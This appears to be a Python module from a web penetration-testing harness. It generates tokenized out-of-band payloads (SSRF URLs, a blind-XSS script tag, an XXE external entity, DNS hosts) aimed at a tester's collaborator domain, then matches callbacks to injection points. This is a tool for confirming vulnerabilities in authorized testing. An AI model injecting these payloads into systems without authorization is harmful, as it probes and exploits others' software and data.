"""Out-of-band (OOB) payloads for blind vulns - SSRF, blind XSS, XXE, DNS.

Many high-value bugs don't reflect in the response; you prove them with a
callback to a collaborator you control. Run `interactsh-client` (ProjectDiscovery)
or Burp Collaborator to get a domain, point this at it, and the unique token in
each payload tells you WHICH injection fired when a hit lands.

The harness generates and correlates payloads; your collaborator catches the
hits. (A built-in OAST server is a future upgrade.)
"""
from __future__ import annotations

import secrets
from dataclasses import dataclass, field


@dataclass
class OOBSession:
    collaborator: str                      # e.g. abcd1234.oast.site  (from interactsh-client)
    log: dict = field(default_factory=dict)   # token -> context (where it was injected)

    def _token(self) -> str:
        return "cb" + secrets.token_hex(5)

    def _host(self, token: str) -> str:
        return f"{token}.{self.collaborator}"

    def payload(self, kind: str, context: str) -> dict:
        """Generate a unique OOB payload of `kind`, remembering where it went."""
        token = self._token()
        host = self._host(token)
        p = {
            "ssrf": f"http://{host}/",
            "ssrf-https": f"https://{host}/",
            "dns": host,
            "blind-xss": f'"><script src=//{host}></script>',
            "xxe": (f'<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM '
                    f'"http://{host}/">]><r>&x;</r>'),
            "redirect": f"http://{host}/",
        }.get(kind)
        if p is None:
            raise ValueError(f"unknown OOB kind: {kind}")
        self.log[token] = {"kind": kind, "context": context, "host": host}
        return {"token": token, "host": host, "payload": p, "kind": kind, "context": context}

    def resolve(self, hit_host: str) -> dict | None:
        """Given a collaborator hit (e.g. 'cbXXXX.abcd.oast.site'), find its context."""
        for token, ctx in self.log.items():
            if token in hit_host:
                return {"token": token, **ctx, "confirmed": True}
        return None
